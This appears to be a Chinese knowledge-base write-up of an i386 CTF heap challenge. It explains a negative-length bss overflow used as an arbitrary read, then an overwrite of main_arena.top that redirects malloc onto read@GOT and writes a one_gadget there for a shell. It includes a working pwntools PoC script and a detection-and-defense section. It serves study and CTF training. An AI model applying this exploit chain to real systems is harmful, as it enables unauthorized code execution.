---
id: binary-pwn-heap-i386-negative-len-arb-read-exchange-mainarena-top-got-onegadget
title: i386 资料管理题：atoi 负长度走 bss 分支的 read 巨值溢出伪造 buf/nbytes 泄任意地址；一次性 Exchange 的 *(a+12)=b 改写 main_arena.top 到 read@GOT 前，malloc 落点覆盖 GOT 写 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: neg-length-bss-overflow-arb-read-exchange-write-mainarena-top-got-onegadget
tags:
- pwn
- i386
- negative-length
- bss-overflow
- arbitrary-read
- main-arena
- top-chunk
- got-overwrite
- onegadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1493
  verified_at: '2026-12-22T00:03:27+08:00'
  notes: 已对照原文全文与全部10张截图核对：Create/Print/Update/Exchange 反编译、checksec、vmmap、one_gadget 输出与 exp 一致；负长度 read 溢写 bss 伪造 buf/nbytes 任意读、一次性 Exchange 的 *(a+12)=b 改 main_arena.top、假 top 切块返回 0x0804B004 覆盖 read@GOT 为 one_gadget 链条成立；修正 one_gadget 第三参数表述为 environ；未验证点：原 exp 未在本地复现，libc 偏移依赖目标环境
url: /docs/binary/pwn/heap/binary-pwn-heap-i386-negative-len-arb-read-exchange-mainarena-top-got-onegadget/
draft: false
kb_aliases:
- 负长度 read 溢出 bss 伪造 nbytes 任意读
- Exchange +12 交叉写任意地址
- 改 main_arena.top 让 malloc 落到 GOT
- malloc 返回 read@GOT 写 one_gadget
- atoi 负长度转 size_t 巨值 read
---

## 一句话结论

i386 资料管理菜单题（Create/Print/Update/Exchange，Partial RELRO、Canary、NX、No PIE）：Create/Update 用 `atoi`/`scanf("%d")` 读名字长度存进有符号 `nbytes`，`nbytes <= 8`（可为负）时走 bss 分支执行 `read(0, &buf, nbytes)`——负数按 `size_t` 变巨大长度，可从全局指针变量 `buf` 起任意长溢写 bss，伪造 `buf` 指针与 `nbytes` 后 Print 的 `printf("Your name: %s", buf)` 变成任意地址读（泄 printf@GOT 算 libc）；Exchange 是一次性原语，对两个用户给的 4 字节地址 a、b 执行 `*(u32*)(a+12)=b; *(u32*)(b+12)=a`，用它把 `main_arena.top` 改成 read@GOT-0x10（0x0804AFFC），随后 Update 的 `malloc(20)` 从假 top 切块返回 0x0804B004，写入 `'a'*8+p32(one_gadget)` 恰好把 read@GOT（0x0804B00C）覆盖为 one_gadget，下一次菜单 read() 跳到 one_gadget 拿 shell。

## 原理

- **长度来源与两条分支**：Create 用 `read(0, tmp, 0x14); nbytes = atoi(tmp);` 取长度，Update 用 `scanf("%d", &nbytes)`；`nbytes` 是有符号 int。`if (nbytes > 8)` 为真才 `buf = malloc(nbytes); read(0, buf, nbytes)`；否则走 bss 分支 `read(0, &buf, nbytes)`（Update 里还要求新 `nbytes <= 旧值 v1` 才走这条）。负数不满足 `> 8`，作为 `read` 的 `size_t` 长度变成 ~4GB，`read` 在收到当前可用字节后返回——即一次负长度就是「从 bss 全局 `buf` 变量起、按实际发送长度覆写」的任意长写原语。
- **伪造 `buf` 与 `nbytes` 得到任意地址读**：向 `&buf` 写 12 字节 payload `p32(addr) + 'a'*4 + p32(10)`，把全局 `buf` 指针设为 `addr`，并让 `nbytes` 成为 >8（exp 写 10）。Print 的逻辑是 `if ((signed int)nbytes <= 0 || (signed int)nbytes > 8) printf("Your name: %s\n", buf); else printf("Your name: %s\n", &buf);`，`nbytes>8` 分支把 `buf` 当字符串读出 → 任意地址读；exp 取输出 `"Your name: "` 之后 4 字节按小端还原成该地址的 4 字节值。`leak(printf@GOT)` 得 printf 真实地址，`libc_base = leak - 0x49670`（该题本地 i386 libc-2.23 的 printf 偏移，换 libc 需重算）。
- **Exchange 的 `+0xc` 交叉写**：菜单 4（"Exchange other's age"）读两个 4 字节地址 a、b，执行 `*(u32*)(a+12) = b; *(u32*)(b+12) = a;`（反编译为 `*(buf+12)=v2; *(v2+12)=buf`），且只能执行一次（全局 dword_804B09C 置 1，之后再调返回 "You can't do that twice"）。它还带一条范围检查：`a > 0x0804B078 && a < &read`（或 b 满足）则 `exit(0)`；但按 vmmap 代码段为 0x08048000–0x0804A000，`&read`（PLT 桩）低于 0x0804B078，无符号比较下区间恒空、检查形同虚设——真正的约束只有 `a+12`、`b+12` 必须可写（vmmap：bss/GOT 页 0x0804B000–0x0804C000 rw-p，libc 数据段 rw-p，text/rodata 不可写）。
- **改 `main_arena.top` 让 malloc 落到 GOT**：取 a = `&main_arena.top - 0xc = main_arena + 0x24`、b = `read@GOT - 0x10 = 0x0804AFFC`（exp 写作 `0x0804B004-0x8`，即「期望 malloc 返回 0x0804B004」减 8）。Exchange 执行 `*(main_arena+0x24+0xc)=0x0804AFFC` → `main_arena.top = 0x0804AFFC`；另一侧 `*(0x0804AFFC+0xc)=main_arena+0x24` 写到 0x0804B008，随后会被名字数据覆盖。
- **假 top 切块 + 写 one_gadget**：Update 送 namelen 20（>8）→ `malloc(20)` 走 top 分配：glibc 2.23 把 0x0804AFFC 当 top chunk，其 size 字段在 0x0804B000（.got.plt[0] 原值作为大数通过检查），切块后返回 `chunk2mem = 0x0804B004`；接着 `read(0, buf, 20)` 写入 `'a'*8 + p32(one_gadget)`，其中 one_gadget 正好落在 0x0804B004+8 = 0x0804B00C 的 read@GOT 上。
- **触发 one_gadget**：Update 完成回到菜单，主循环 `putchar('>'); read(0, &tmp, 0x14);` 这次 `read@plt` 跳到 one_gadget。取 libc_base + 0x5fbc6（`execve("/bin/sh", [esp], environ)` 型 one_gadget，约束 `esi` 为 libc GOT 地址、`[esp] == NULL`；该 read 调用点满足），得 shell（原文运行截图可见 `id`/`ls` 输出）。
- **为什么成立**：Partial RELRO + No PIE 让 GOT 固定可写；`read` 的长度取自 `atoi`/`scanf` 的有符号结果且未校验符号；全局指针 `buf` 与 `nbytes` 等 bss 字段可被同一次溢出改写；程序还提供了能写任意可写地址的 Exchange `+12` 原语，可直接改 libc 的 `main_arena.top` 而无需堆漏洞。

## 触发条件

- i386、Partial RELRO、No PIE（.got.plt 地址固定可写）；有 Canary/NX 但不依赖栈溢出。
- 长度来自 `atoi`/`scanf("%d")` 的有符号 int，负数会走进 `read(0, &buf, nbytes)`（或 `read(0, buf, nbytes)`）分支且长度按 `size_t` 使用。
- 全局 `buf` 指针与 `nbytes` 等字段在 bss 相邻，一次负长度 read 可同时改写。
- Print 按 `nbytes` 分支用 `printf("%s", buf)` 打印，可把伪造指针变成任意地址读。
- 存在一次性「用户给两个地址 a、b → `*(u32*)(a+0xc)=b; *(u32*)(b+0xc)=a`」的写原语，且 a、b 可指向 libc 数据段（范围检查不拦）。
- 目标 libc 的 `main_arena` 与 `top` 偏移已知（本例 main_arena+0x30），且假 top 的 size 槽（read@GOT-0x10+4）处有足够大的数值能通过 top 切块检查；有满足调用点约束的 one_gadget。

## 利用步骤

1. 逆向确认 Create/Update 的长度处理：`nbytes` 为 signed；`nbytes > 8` 才 malloc，否则 `read(0, &buf, nbytes)`；标明全局 `buf`、`nbytes`、age（0x0804B098）、一次性 flag（0x0804B09C）与 GOT（.got.plt 起 0x0804B000，read@GOT≈0x0804B00C）的地址。
2. 先按正常长度创建资料（exp：name len 10 → 走 malloc 分支，全局 `nbytes=10`，使 Update 的 `nbytes <= 旧值` 条件成立）。
3. 泄 libc：Update 送 namelen `-10` → `read(0, &buf, -10)`；送 `p32(printf@GOT) + 'a'*4 + p32(10)` 再送 age；随后 Print（菜单 2）从 `"Your name: "` 后取 4 字节小端得 printf 地址，`libc_base = printf - 0x49670`（以实际 libc 偏移重算）。
4. 计算 `main_arena = libc_base + 0x1b2780`、`top = main_arena + 0x30`（i386 glibc 2.23：mutex 4 + flags 4 + fastbinsY[10] 0x28 后即 top），`read@GOT = 0x0804B00C`。
5. 触发一次性 Exchange（菜单 4）：Person 1 送 `top - 0xc`（= main_arena+0x24）、Person 2 送 `read@GOT - 0x10`（0x0804AFFC）→ `main_arena.top = 0x0804AFFC`（辅写 0x0804B008 之后会被覆盖）。
6. Update 送 namelen `20`（>8 → `malloc(20)`）：从假 top 0x0804AFFC 切块返回 0x0804B004；送 `'a'*8 + p32(libc_base + 0x5fbc6)` 写入 0x0804B004..，把 0x0804B00C 的 read@GOT 改成 one_gadget；再按提示送 age。
7. 回菜单后主循环 `read(0, &tmp, 0x14)` 经 read@GOT 跳到 one_gadget → `execve("/bin/sh", [esp], environ)`；送 `id`/`ls` 验证 shell。
8. 失败排查：`malloc(20)` 没返回 GOT 前地址 → 核对 top=main_arena+0x30、`*(0x0804B000)` 是否够大/低 3 位、是否被 fastbin 抢答；`libc_base` 偏移不对 → 换目标 libc 的 printf 偏移；one_gadget 不中 → 换 one_gadget 或核对 `[esp]==NULL`、`esi` 约束。

## PoC

（按原文 exp 整理的最小骨架；偏移为该题本地 i386 libc-2.23 实测值，换 libc/环境需重算）

```python
from pwn import *
context(arch='i386', os='linux')
io = process('./chall')                  # 原题本地路径略
elf = ELF('./chall')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')    # 本地 i386 libc-2.23
PRINTF_OFF = 0x49670                     # 该 libc 的 printf 偏移
MAGIC = 0x5fbc6                          # one_gadget: execve("/bin/sh",[esp],...), esi=libc GOT, [esp]==NULL

def cr_up(choose, name_len, name, age):
    io.recvuntil('>')
    io.send(choose)
    io.recv()
    io.sendline(name_len)
    io.recvuntil('Input your name:\n')
    io.sendline(name)
    io.recvuntil('Input your age:\n')
    io.sendline(age)

def print_leak():
    io.recvuntil('>'); io.sendline('2')
    data = io.recv().splitlines()[0][11:15][::-1]     # "Your name: " 后 4 字节
    return u32(data)

def exchange(a, b):
    io.sendline('4'); io.recvuntil('Person 1:'); io.send(p32(a))
    io.recvuntil('Person 2:'); io.send(p32(b))

def leak(addr):
    payload = p32(addr) + b'a'*4 + p32(10)   # 伪造 buf 指针 + 令 nbytes>8
    cr_up(b'3', b'-10', payload, b'10')      # Update namelen=-10 -> read(0,&buf,-10) 巨值溢出
    return print_leak()

cr_up(b'1', b'10', b'a'*8, b'1'*12)          # Create 走 malloc 分支，全局 nbytes=10
printf_got = elf.got['printf']
libc_base = leak(printf_got) - PRINTF_OFF
one = libc_base + MAGIC
main_arena = libc_base + 0x1b2780
top = main_arena + 0x30

# Exchange +0xc：*(a+12)=b → main_arena.top = 0x0804AFFC (= read@GOT - 0x10)
exchange(top - 0xc, 0x0804B004 - 0x8)
# malloc(20) 从假 top 返回 0x0804B004，'a'*8 + p32(one) 的 one 落在 0x0804B00C (read@GOT)
cr_up(b'3', b'20', b'a'*8 + p32(one), b'20')
io.interactive()                             # 菜单 read() 经 read@GOT → one_gadget
```

要点：每次 `leak()` 都要再用一次负长度 Update 把 `buf`/`nbytes` 重置为新伪造值；Exchange 只能用一次（调后置 flag），a、b 的 `+12` 都必须可写；`0x0804B004-0x8` 就是「想让 malloc 返回的地址 - 8」= 假 top chunk 地址，`read@GOT` 实际按目标 `.got.plt` 布局核对（本例 0x0804B00C）。

## 变体与关联

- 关联：[[binary-pwn-heap-unsorted-bin-attack-main-arena-top-pointer-got-hijack]]（同样「改 main_arena.top 让下一次 malloc 落到 GOT」，那条靠 unsorted bin attack 写 top 字段地址再经 edit 改 top；本条是 bss 负长度溢出 + 一次性 `*(a+0xc)=b` 原语直接改 top）。
- 关联：[[binary-pwn-heap-house-of-force-topchunk-to-malloc-hook]]、[[binary-pwn-heap-house-of-force-negative-alloc-tcache-header-poison-malloc-hook]]（House of Force 系「控 top 指针让 malloc 返回任意地址」的近亲）。
- 关联：[[ctf-pwn-signed-length-unsigned-param-amplify-password-blank-ret2libc]]（同为有符号长度转无符号巨值放大读写的入口）。
- 关联：[[binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget]]（另一个「越界写全局指针 + 改 GOT + one_gadget」的菜单题链）。
- 变体：Exchange 的 `+0xc` 偏移在本例对应 age 字段（`*(a+12)=b`），换题可能是别的固定偏移；若 `+12` 不可写则需另找写原语（如溢出直接改 top）。
- 变体：无 main_arena 偏移时也可改其它 malloc 元数据（如 fastbin head）让 malloc 返回 GOT 前地址；Full RELRO 下改打 `__malloc_hook`/`__free_hook` 等可写钩子。
- 边界：PIE 下 GOT 地址未知需先泄；Full RELRO 下改 GOT 不成立；glibc 2.26+ 的 main_arena/one_gadget 偏移与 tcache 行为不同需重核。

## 检测与防御

- 构建加固：Full RELRO（GOT 只读）+ PIE 使固定 GOT/PLT 地址失效；开 `-fstack-protector` 之外关键是别让长度进 `read` 前不校验。
- 代码修复：进入 `read`/`memcpy` 的长度必须先做有符号判断再转 `size_t`（`if (n <= 0 || n > sizeof(buf))`）；全局 `buf`/`nbytes` 不要与可溢出的输入区相邻；Print 的 `%s` 打印受控对象前核验指针范围与长度；Create/Update 的「bss 小缓冲区」分支同样要按缓冲区大小限制。
- 最小权限原语：像 Exchange 这种「用户给地址 + 固定偏移写」的功能必须对两个地址做严格白名单（本进程对象内），禁止指向 libc/GOT；一次性 flag 也要按会话/状态管理。
- 检测：运行期监控 `main_arena.top` 是否落在 `[heap]` 映射内（指向 bss/GOT 即强信号），监控对 `.got.plt` 的写入；交互日志出现负 namelen、单次 read 吃入超长 payload、malloc 返回 GOT/模块段地址等模式，即为该链特征。
